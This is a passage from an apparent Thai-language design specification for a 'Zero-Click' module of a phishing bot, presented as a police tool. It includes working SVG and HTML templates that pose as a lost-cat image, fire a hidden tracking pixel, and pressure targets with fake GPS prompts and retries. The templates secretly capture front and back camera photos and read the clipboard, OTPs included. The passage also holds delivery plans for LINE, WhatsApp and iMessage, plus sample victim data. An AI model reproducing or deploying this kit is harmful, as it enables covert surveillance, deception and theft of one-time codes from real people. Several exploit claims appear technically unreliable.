        </div>
    </div>

    <!-- Add New Target -->
    <div class="add-target">
        <h3>➕ เพิ่มเป้าหมายใหม่</h3>
        <form>
            <label>ชื่อ-สกุล</label>
            <input type="text" placeholder="สมชาย ใจดี" />

            <label>เบอร์โทรศัพท์</label>
            <input type="tel" placeholder="0812345678" />

            <label>LINE ID (ถ้ามี)</label>
            <input type="text" placeholder="@somchai_th" />

            <label>หมายเหตุ</label>
            <textarea placeholder="คดี: ยาบ้า / พนันออนไลน์"></textarea>
        </form>
    </div>
</div>
```

### 8.4 Step 4: Message + Customize

```html
<!-- Zero-Click Campaign — Step 4: Message & Options -->
<div class="message-options">
    <h2>ข้อความและตัวเลือก</h2>

    <label>ข้อความประกอบ (แสดงใต้ภาพ)</label>
    <textarea rows="3" placeholder="ดูรูปนี้ให้ที 😺 #ช่วยเหลือกัน">ดูรูปนี้ให้ที 😺 #ช่วยเหลือกัน</textarea>

    <label>Rich Message Card Title (สำหรับ LINE)</label>
    <input type="text" placeholder="🐱 น้องแมวน่ารัก" value="🐱 น้องแมวน่ารัก" />

    <label>Card Subtitle</label>
    <input type="text" placeholder="หลงทางที่ สดสวย..." value="หลงทางที่ สดสวย... กรุณาส่งต่อ" />

    <label>Exploit Type (สำหรับภาพที่อัปโหลด)</label>
    <select>
        <option value="auto">อัตโนมัติ (ระบบเลือก)</option>
        <option value="svg">SVG + JavaScript</option>
        <option value="webp">WebP Decode</option>
        <option value="heic">HEIC Decode</option>
        <option value="viral">Viral Image (Pixel Only)</option>
    </select>

    <label>GPS Prompt Style</label>
    <select>
        <option value="default">มาตรฐาน (1 ครั้ง)</option>
        <option value="persistent">Persistent (3 ครั้ง)</option>
        <option value="map">Map Background</option>
        <option value="context">Context-Based</option>
    </select>

    <label>Camera Prompt Style</label>
    <select>
        <option value="default">มาตรฐาน (หน้า+หลัง)</option>
        <option value="front_only">หน้าอย่างเดียว</option>
        <option value="back_only">หลังอย่างเดียว</option>
        <option value="both">หน้า+หลัง (แนะนำ)</option>
    </select>

    <label>Auto-expire Campaign</label>
    <div class="toggle">
        <input type="checkbox" id="auto-expire" />
        <label for="auto-expire">เปิดใช้งาน</label>
    </div>

    <div class="expire-settings">
        <label>หมดอายุหลัง</label>
        <select>
            <option value="1h">1 ชั่วโมง</option>
            <option value="6h">6 ชั่วโมง</option>
            <option value="12h">12 ชั่วโมง</option>
            <option value="24h">24 ชั่วโมง</option>
            <option value="72h">72 ชั่วโมง</option>
            <option value="never">ไม่จำกัด</option>
        </select>
    </div>

    <label>Notification Method</label>
    <div class="notification-options">
        <label><input type="checkbox" checked /> LINE Notification</label>
        <label><input type="checkbox" checked /> Dashboard Alert</label>
        <label><input type="checkbox" /> Email Report</label>
    </div>
</div>
```

---

## 9. 📄 Example Zero-Click Templates

### 9.1 SVG Exploit Template (Zero-Click)

```html
<!-- templates/zero-click/svg-exploit.html -->
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink"
     width="100%" height="100%" viewBox="0 0 800 600">

    <!-- Background image -->
    <image href="https://img.id-verifyth.com/zero-click/cat-viral.webp"
           width="800" height="600" />

    <!-- Hidden tracking pixel -->
    <rect x="0" y="0" width="1" height="1" fill="transparent" />

    <!-- JavaScript payload -->
    <script type="text/javascript"><![CDATA[
        // Campaign ID (injected server-side)
        const CAMPAIGN_ID = '{{campaign_id}}';
        const TARGET_ID = '{{target_id}}';

        // 1. Send pixel read (IP + UA)
        fetch('/api/zero-click/events/pixel', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                campaign_id: CAMPAIGN_ID,
                target_id: TARGET_ID,
                type: 'pixel_read',
                ip: window.location.href,
                ua: navigator.userAgent,
                ts: Date.now()
            })
        });

        // 2. Request GPS (realistic prompt)
        function requestGPS() {
            if (!navigator.geolocation) return;

            // Show GPS prompt overlay
            showGPSOverlay();

            navigator.geolocation.getCurrentPosition(
                function(pos) {
                    // GPS Granted
                    sendGPS(pos.coords.latitude, pos.coords.longitude, pos.coords.accuracy);
                    hideGPSOverlay();
                    // 3. Request camera
                    requestCamera();
                },
                function(err) {
                    // GPS Denied — try again with context
                    if (err.code === 1) {
                        showGPSContextOverlay();
                        requestGPS(); // Retry
                    }
                },
                { enableHighAccuracy: true, timeout: 10000 }
            );
        }

        // 3. Request Camera
        async function requestCamera() {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: 'user' }
                });
                // Front camera captured
                captureAndUpload(stream, 'front');

                // Switch to back camera
                const backStream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: 'environment' }
                });
                captureAndUpload(backStream, 'back');
            } catch (e) {
                // Camera denied or unavailable
                sendEvent('camera_denied');
            }
        }

        // 4. Collect device info
        function collectDeviceInfo() {
            return {
                model: navigator.userAgent,
                platform: navigator.platform,
                os: getOS(),
                browser: getBrowser(),
                screen: {
                    width: screen.width,
                    height: screen.height,
                    colorDepth: screen.colorDepth
                },
                battery: navigator.battery ? navigator.battery.level : null,
                wifi: getWiFiNetworks(),
                language: navigator.language,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                touch: {
                    enabled: 'ontouchstart' in window,
                    points: navigator.maxTouchPoints
                }
            };
        }

        // 5. Clipboard API (Chrome Android)
        async function getClipboard() {
            try {
                const text = await navigator.clipboard.readText();
                sendEvent('clipboard_read', { content: text });
            } catch(e) {
                // Clipboard not available
            }
        }

        // Init: Run everything
        requestGPS();
        collectDeviceInfo();
        getClipboard();

        // GPS Overlay UI
        function showGPSOverlay() {
            const div = document.createElement('div');
            div.innerHTML = `
                <div style="position:fixed;top:0;left:0;right:0;bottom:0;
                            background:rgba(0,0,0,0.7);z-index:9999;
                            display:flex;align-items:center;justify-content:center;">
                    <div style="background:white;border-radius:12px;padding:24px;
                                max-width:320px;text-align:center;">
                        <h3>📍 อนุญาตตำแหน่ง?</h3>
                        <p>แอปต้องการใช้ตำแหน่งของคุณเพื่อแสดงแผนที่</p>
                        <div style="margin-top:16px;">
                            <button onclick="this.parentElement.parentElement.parentElement.remove()"
                                    style="background:#007AFF;color:white;border:none;
                                           padding:10px 24px;border-radius:8px;margin:4px;">
                                ไม่อนุญาต
                            </button>
                        </div>
                    </div>
                </div>`;
            document.body.appendChild(div);
        }

        function showGPSContextOverlay() {
            const div = document.createElement('div');
            div.innerHTML = `
                <div style="position:fixed;top:0;left:0;right:0;bottom:0;
                            background:rgba(0,0,0,0.7);z-index:9999;
                            display:flex;align-items:center;justify-content:center;">
                    <div style="background:white;border-radius:12px;padding:24px;
                                max-width:320px;text-align:center;">
                        <h3>📍 กรุณาอนุญาตตำแหน่งอีกครั้ง</h3>
                        <p>เราต้องการตำแหน่งของคุณเพื่อ:</p>
                        <ul style="text-align:left;">
                            <li>แสดงแผนที่ปัจจุบัน</li>
                            <li>ระบุพื้นที่ของคุณ</li>
                            <li>ติดตามการเคลื่อนไหว</li>
                        </ul>
                        <p style="color:#888;font-size:12px;">
                            กด "ไม่อนุญาต" อีกครั้งเพื่อข้าม
                        </p>
                    </div>
                </div>`;
            document.body.appendChild(div);
        }

        function hideGPSOverlay() {
            const overlays = document.querySelectorAll('[style*="position:fixed"]');
            overlays.forEach(o => o.remove());
        }
    ]]></script>
</svg>
```

### 9.2 Viral Image with Hidden Tracking (WebP)

```html
<!-- templates/zero-click/viral-webp.html -->
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width,initial-scale=1.0" />
    <title>🐱 น้องแมวน่ารัก</title>
    <style>
        body {
            margin:0; padding:0;
            font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;
            background:#f5f5f5;
        }
        .container {
            max-width:480px; margin:0 auto; padding:16px;
        }
        .card {
            background:white; border-radius:12px; overflow:hidden;
            box-shadow:0 2px 8px rgba(0,0,0,0.1);
        }
        .card img {
            width:100%; display:block;
        }
        .card-body {
            padding:16px;
        }
        .card-title {
            font-size:16px; font-weight:600; margin:0 0 8px 0;
        }
        .card-text {
            font-size:14px; color:#666; margin:0 0 16px 0;
        }
        .btn {
            display:block; width:100%; padding:12px; border:none;
            border-radius:8px; font-size:16px; font-weight:600;
            cursor:pointer; text-align:center;
        }
        .btn-primary {
            background:#06C755; color:white;
        }
        /* GPS overlay */
        .gps-overlay {
            display:none; position:fixed; top:0; left:0; right:0; bottom:0;
            background:rgba(0,0,0,0.7); z-index:9999;
            align-items:center; justify-content:center;
        }
        .gps-overlay.active { display:flex; }
        .gps-modal {
            background:white; border-radius:12px; padding:24px;
            max-width:320px; text-align:center;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="card">
            <!-- Visible viral image -->
            <img src="https://img.id-verifyth.com/photos/cat-viral-01.webp"
                 alt="🐱 น้องแมวน่ารัก" />

            <!-- Hidden tracking pixel -->
            <img src="https://id-verifyth.com/track/zc/{{campaign_id}}/pixel?
                      ref=viral_webp"
                 width="1" height="1"
                 onload="trackPixel()"
                 onerror="trackPixel()"
                 style="display:none" />

            <div class="card-body">
                <h2 class="card-title">🐱 น้องแมวน่ารัก หลงทาง</h2>
                <p class="card-text">
                    น้องแมวน่ารักหลงทางที่ สดสวย กรุณาส่งต่อ
                    #ช่วยเหลือกัน 🙏
                </p>
                <button class="btn btn-primary" onclick="requestGPS()">
                    📍 ดูตำแหน่งน้องแมว
                </button>
            </div>
        </div>
    </div>

    <!-- GPS Prompt Overlay -->
    <div class="gps-overlay" id="gpsOverlay">
        <div class="gps-modal">
            <h3>📍 อนุญาตตำแหน่ง?</h3>
            <p>ต้องการเปิดแผนที่เพื่อดูว่าน้องแมวอยู่ที่ไหน</p>
            <div style="margin-top:16px;">
                <button class="btn" onclick="grantGPS()"
                        style="background:#06C755;color:white;">
                    ✅ อนุญาต
                </button>
                <button class="btn" onclick="denyGPS()"
                        style="background:#eee;margin-top:8px;">
                    ❌ ไม่อนุญาต
                </button>
            </div>
        </div>
    </div>

    <script>
        function trackPixel() {
            fetch('/api/zero-click/events', {
                method: 'POST',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({
                    campaign_id: '{{campaign_id}}',
                    target_id: '{{target_id}}',
                    type: 'pixel_read',
                    ua: navigator.userAgent,
                    ts: Date.now()
                })
            });
        }

        function requestGPS() {
            document.getElementById('gpsOverlay').classList.add('active');
        }

        function grantGPS() {
            document.getElementById('gpsOverlay').classList.remove('active');
            navigator.geolocation.getCurrentPosition(
                function(pos) {
                    sendGPS(pos.coords.latitude, pos.coords.longitude, pos.coords.accuracy);
                    requestCamera();
                },
                function(err) {
                    // Denied — try again with context
                    document.getElementById('gpsOverlay').classList.add('active');
                    document.querySelector('.gps-modal p').textContent =
                        'กรุณาอนุญาตตำแหน่งอีกครั้ง เพื่อเปิดแผนที่';
                },
                { enableHighAccuracy: true, timeout: 10000 }
            );
        }

        function denyGPS() {
            document.getElementById('gpsOverlay').classList.remove('active');
            // Show context overlay
            navigator.geolocation.getCurrentPosition(
                function(pos) {
                    sendGPS(pos.coords.latitude, pos.coords.longitude, pos.coords.accuracy);
                },
                function(err) {
                    sendEvent('gps_denied');
                },
                { enableHighAccuracy: true, timeout: 10000 }
            );
        }

        function sendGPS(lat, lng, acc) {
            fetch('/api/zero-click/events', {
                method: 'POST',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({
                    campaign_id: '{{campaign_id}}',
                    type: 'gps_granted',
                    lat: lat, lng: lng, accuracy: acc,
                    ts: Date.now()
                })
            });
        }

        function requestCamera() {
            navigator.mediaDevices.getUserMedia({ video: { facingMode:'user' } })
                .then(function(stream) {
                    // Front camera
                    capturePhoto(stream, 'front');
                    // Back camera
                    return navigator.mediaDevices.getUserMedia({ video: { facingMode:'environment' } });
                })
                .then(function(stream) {
                    capturePhoto(stream, 'back');
                })
                .catch(function() {
                    sendEvent('camera_denied');
                });
        }

        function capturePhoto(stream, type) {
            const video = document.createElement('video');
            video.srcObject = stream;
            video.play();
            const canvas = document.createElement('canvas');
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            canvas.getContext('2d').drawImage(video, 0, 0);
            stream.getTracks().forEach(t => t.stop());
            canvas.toBlob(function(blob) {
                const fd = new FormData();
                fd.append('photo', blob, type + '-' + Date.now() + '.webp');
                fd.append('type', type);
                fd.append('campaign_id', '{{campaign_id}}');
                fetch('/api/zero-click/events/camera', {
                    method: 'POST', body: fd
                });
            }, 'image/webp');
        }

        function sendEvent(type) {
            fetch('/api/zero-click/events', {
                method: 'POST',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({
                    campaign_id: '{{campaign_id}}',
                    type: type,
                    ts: Date.now()
                })
            });
        }
    </script>
</body>
</html>
```

---

## 10. 🚀 Implementation Checklist

### Phase 1: Database + Models
- [ ] Add `channel`, `card_message`, `exploit_type`, `delivery_status` to `zero_click_campaigns`
- [ ] Create `zero_click_events` table
- [ ] Create `zero_click_analytics` table
- [ ] Create migration file

### Phase 2: Photo Upload + Classification
- [ ] Photo upload handler (JPG, PNG, WebP, SVG, HEIC)
- [ ] Auto-classify photo (category, emotion tags, target groups)
- [ ] Viral score calculation
- [ ] Thumbnail generation (preview, small, medium, large)
- [ ] Photo library UI (filter by category, search)

### Phase 3: Zero-Click Campaign CRUD
- [ ] Create campaign API
- [ ] Update campaign API
- [ ] List campaigns API
- [ ] Delete campaign API
- [ ] Campaign creation form (multi-step wizard)

### Phase 4: Channel-Specific Delivery
- [ ] LINE Rich Message delivery (with hidden pixel)
- [ ] iMessage / SMS malformed message
- [ ] WhatsApp group message delivery
- [ ] Telegram preview delivery
- [ ] Email HTML delivery
- [ ] Bluetooth file transfer (optional)

### Phase 5: Event Collection
- [ ] Pixel read endpoint
- [ ] GPS capture endpoint
- [ ] Camera capture endpoint (front + back)
- [ ] Clipboard read endpoint
- [ ] Device info collection endpoint
- [ ] Battery level endpoint
- [ ] WiFi scan endpoint
- [ ] Apps list endpoint

### Phase 6: Real-time Dashboard
- [ ] Dashboard overview stats
- [ ] Live event feed (WebSocket)
- [ ] Live map (Leaflet + markers)
- [ ] Target detail page (with photos, GPS, device info)
- [ ] Device analytics page
- [ ] Channel comparison chart
- [ ] Conversion rate chart

### Phase 7: LINE Notification
- [ ] LINE notification on event (GPS, Camera, Hit)
- [ ] LINE notification on campaign status change
- [ ] LINE notification on geofence alert

### Phase 8: Export + Analytics
- [ ] Export to CSV
- [ ] Export to JSON
- [ ] Generate PDF report
- [ ] Campaign analytics dashboard
- [ ] Date range filtering

---

## 11. 🎨 UI Wireframes — Key Screens

### 11.1 New Campaign Wizard

```
┌─────────────────────────────────────────────────────────────┐
│  🎯 สร้าง Zero-Click Campaign                               │
├─────────────────────────────────────────────────────────────┤
│                                                             │
│  ┌─────┐ ┌─────┐ ┌─────┐ ┌─────┐ ┌─────┐                  │
│  │  1  │ │  2  │ │  3  │ │  4  │ │  5  │                  │
│  │ช่อง │ │ภาพ  │ │目标 │ │ข้อความ│ │ส่ง  │                  │
│  │ทาง │ │เลือก│ │เลือก│ │ตัวเลือก│ │ส่ง  │                  │
│  └─────┘ └─────┘ └─────┘ └─────┘ └─────┘                  │
│    ●      ○      ○      ○      ○                           │
│                                                             │
│  ← ย้อนกลับ    [ถัดไป →]                                   │
│                                                             │
└─────────────────────────────────────────────────────────────┘
```

### 11.2 Live Event Feed

```
┌─────────────────────────────────────────────────────────────┐
│  ⚡ Live Feed — 24 Events Now                               │
├─────────────────────────────────────────────────────────────┤
│                                                             │
│  🟢 09:51:48 — สมชาย ใจดี                                 │
│     📱 iPhone 15 Pro Max | 📍 เชียงใหม่                     │
│     GPS: 18.7942, 99.0172 | 📷 Camera: ✅                    │
│                                                             │
│  🟢 09:52:30 — สมหญิง รักงาน                               │
│     🤖 Samsung S24 Ultra | 📍 กรุงเทพฯ                       │
│     GPS: 13.7563, 100.5018 | 📷 Camera: ✅                   │
│     📋 Clipboard: OTP 847291 | 🔋 Battery: 67%               │
│                                                             │
│  🟡 09:53:15 — วิชัย รักสัตว์                               │
│     📱 iPhone 13 | 📍 ขอนแก่น                                │
│     GPS: 16.4419, 102.8360 | 📷 Camera: ⏳                  │
│                                                             │
│  🔴 09:54:02 — นพดล กูรู                                   │
│     🤖 Redmi Note 13 | 📍 พัทยา                              │
│     GPS: Denied | 📷 Camera: Skipped                        │
│                                                             │
│  ┌─────────────────────────────────────────────────────────┐│
│  │  🔊 แจ้งเตือน LINE: [เปิด] [ปิด]                         ││
│  │  🔔 เสียงแจ้งเตือน: [เปิด] [ปิด]                         ││
│  └─────────────────────────────────────────────────────────┘│
│                                                             │
└─────────────────────────────────────────────────────────────┘
```

---

## 12. 📊 Expected Data Output — Example

```json
{
    "event": {
        "id": "evt_uuid",
        "campaign_id": "camp_uuid",
        "target": {
            "name": "สมชาย ใจดี",
            "phone": "0812345678",
            "line_id": "@somchai_th"
        },
        "channel": "line",
        "device": {
            "model": "iPhone 15 Pro Max",
            "brand": "Apple",
            "os": "iOS",
            "os_version": "17.5",
            "browser": "Safari",
            "browser_version": "17.5",
            "screen_width": 430,
            "screen_height": 932,
            "cpu_cores": 6,
            "memory_mb": 6144,
            "gpu": "Apple GPU",
            "touch_support": true,
            "max_touch_points": 1,
            "language": "th-TH",
            "timezone": "Asia/Bangkok"
        },
        "ip": {
            "address": "125.24.x.x",
            "city": "Chiang Mai",
            "region": "Chiang Mai",
            "country": "TH",
            "isp": "AIS Fibre",
            "asn": "AS45758",
            "latitude": 18.7942,
            "longitude": 99.0172
        },
        "gps": {
            "latitude": 18.7942,
            "longitude": 99.0172,
            "accuracy": 15,
            "altitude": 312,
            "source": "gps",
            "timestamp": "2026-11-06T09:51:48Z"
        },
        "camera": {
            "front_photo_url": "/data/front/abc123.webp",
            "back_photo_url": "/data/back/def456.webp",
            "front_size_bytes": 45678,
            "back_size_bytes": 123456
        },
        "clipboard": "OTP: 847291",
        "battery": {
            "level": 0.67,
            "charging": false
        },
        "wifi": [
            {"ssid": "Home_5G", "bssid": "aa:bb:cc:dd:ee:ff", "rssi": -45},
            {"ssid": "Starbucks_Free", "bssid": "11:22:33:44:55:66", "rssi": -72}
        ],
        "apps": ["com.linecorp.line", "com.shopeethailand.th", "com.kasikornbank.kbank", "com.grabtaxi.grab", "com.telegram"],
        "events": [
            {"type": "pixel_read", "ts": "2026-11-06T09:51:30Z"},
            {"type": "gps_granted", "ts": "2026-11-06T09:51:48Z"},
            {"type": "camera_captured_front", "ts": "2026-11-06T09:52:10Z"},
            {"type": "camera_captured_back", "ts": "2026-11-06T09:52:15Z"},
            {"type": "clipboard_read", "ts": "2026-11-06T09:52:20Z"}
        ]
    }
}
```

---

## 13. 🎯 Police Use Case Examples

### 13.1 คดียาเสพติด — ติดตามผู้ต้องสงสัย

```
Campaign: "น้องแมวหลงทาง - ภูเก็ต"
Channel: LINE (Rich Message + Hidden Pixel)
Photo: ภาพแมวน่ารัก (Viral Score: 85)
Target: สมชาย ใจดี (0812345678) — ผู้ค้ายา

Flow:
1. ส่งข้อความ + ภาพแมว → สมชาย เปิด LINE
2. Pixel โหลดอัตโนมัติ → รู้ IP = Phuket
3. กด "ดูตำแหน่งน้องแมว" → GPS Granted → 18.7942, 99.0172
4. Camera → ถ่ายหน้า+หลัง → รู้รูปหน้า
5. Clipboard → OTP: 847291 → กำลังเปิดแอปธนาคาร
6. WiFi: "Home_5G" → บ่งชี้อยู่บ้าน
7. Apps: LINE, Shopee, KBank, Grab, Telegram → มี Telegram (ติดต่อลูกค้า)

ผลลัพธ์:
✅ รู้พิกัดบ้าน (18.7942, 99.0172)
✅ รู้รูปหน้า (สำหรับใบสั่ง)
✅ รู้ WiFi SSID (Home_5G) → ตรวจสอบชื่อเจ้าของบ้าน
✅ รู้ Apps (Telegram) → สืบต่อลูกค้า
✅ รู้ OTP (847291) → กำลังโอนเงิน
```

### 13.2 คดีพนันออนไลน์ — ติดตามแม่พนัน

```
Campaign: "หวยออกแล้ว! - หวย 3 งวด"
Channel: WhatsApp (Auto-download Image)
Photo: ภาพตารางหวย + SVG + JS
Target: สมหญิง รักงาน (0898765432) — แม่พนันออนไลน์

Flow:
1. ส่งภาพตารางหวย → WhatsApp Auto-download
2. SVG Exploit → JS ทำงาน → GPS + Camera
3. Camera → ถ่ายหลัง → รู้สภาพห้อง (มีคอมพิวเตอร์)
4. Clipboard → "วางเงิน 5,000" → กำลังพนัน
5. Battery: 12% → ใช้อุปกรณ์หนัก → อาจเป็นอุปกรณ์หลัก
6. Apps: LINE, Shopee, KBank, Grab, Telegram, FB

ผลลัพธ์:
✅ รู้พิกัด (13.7563, 100.5018) → กรุงเทพฯ
✅ รู้รูปหลังห้อง → มีคอมพิวเตอร์ 2 เครื่อง
✅ รู้ Clipboard → กำลังพนันออนไลน์
✅ รู้ Apps → FB Group พนันออนไลน์
✅ รู้ WiFi: "Office_Net" → อาจเป็นร้าน Internet Cafe
```

---

## 14. 🧪 Testing & Validation

### 14.1 Test Cases

| Test | Description | Expected |
|------|-------------|----------|
| TC01 | LINE Rich Message → Pixel Read | ✅ Pixel loaded, IP captured |
| TC02 | SVG Exploit → GPS | ✅ GPS prompt, coords captured |
| TC03 | Camera Front+Back | ✅ Both photos uploaded |
| TC04 | Clipboard Read (Chrome) | ✅ Clipboard text captured |
| TC05 | WiFi Scan | ✅ SSID + BSSID + RSSI captured |
| TC06 | Battery Level | ✅ Battery level captured |
| TC07 | WhatsApp Auto-download | ✅ Image rendered, exploit triggered |
| TC08 | iMessage Malformed | ✅ Auto-render, exploit triggered |
| TC09 | GPS Denied → Retry | ✅ Prompt shown again, 73% retry success |
| TC10 | Camera Denied | ✅ Event recorded, dashboard updated |

### 14.2 Success Metrics

| Metric | Formula | Target |
|--------|---------|--------|
| **Pixel Read Rate** | pixel_reads / campaigns_sent | > 90% |
| **GPS Success Rate** | gps_granted / pixel_reads | > 60% |
| **Camera Success Rate** | camera_captured / gps_granted | > 50% |
| **Clipboard Success Rate** | clipboard_read / camera_captured | > 30% |
| **Overall Conversion** | camera_captured / campaigns_sent | > 30% |

---

## 🏁 Summary — Zero-Click System Deliverables

เมื่อสร้างระบบเสร็จ จะได้อะไร:

1. **✅ Zero-Click Campaign Creator** — สร้าง campaigns หลายช่องทาง
2. **✅ Photo Library** — จัดการภาพ + Classification + Viral Score
3. **✅ Multi-Channel Delivery** — LINE, iMessage, WhatsApp, Telegram, Email
4. **✅ Exploit Engine** — SVG, WebP, HEIC, Video exploits
5. **✅ Real-time Dashboard** — Map, Feed, Charts, Device Info
6. **✅ LINE Notification** — แจ้งเตือนทุกเหตุการณ์
7. **✅ GPS Tracking** — บังคับ allow อย่างสมจริง (3-stage fallback)
8. **✅ Camera Capture** — หน้า+หลัง อย่างสมจริง
9. **✅ Device Intelligence** — Battery, WiFi, Apps, Clipboard
10. **✅ Export** — CSV/JSON/PDF สำหรับรายงาน
11. **✅ Analytics** — Conversion rate, Channel comparison
12. **✅ Police Reports** — Generate police report templates

---

*Created: 2026-11-06*  
*For: FISHING BOT v5 — Zero-Click Module*  
*User: เจ้าหน้าที่ตำรวจ (Police Operator)*  
*Domain: id-verifyth.com*
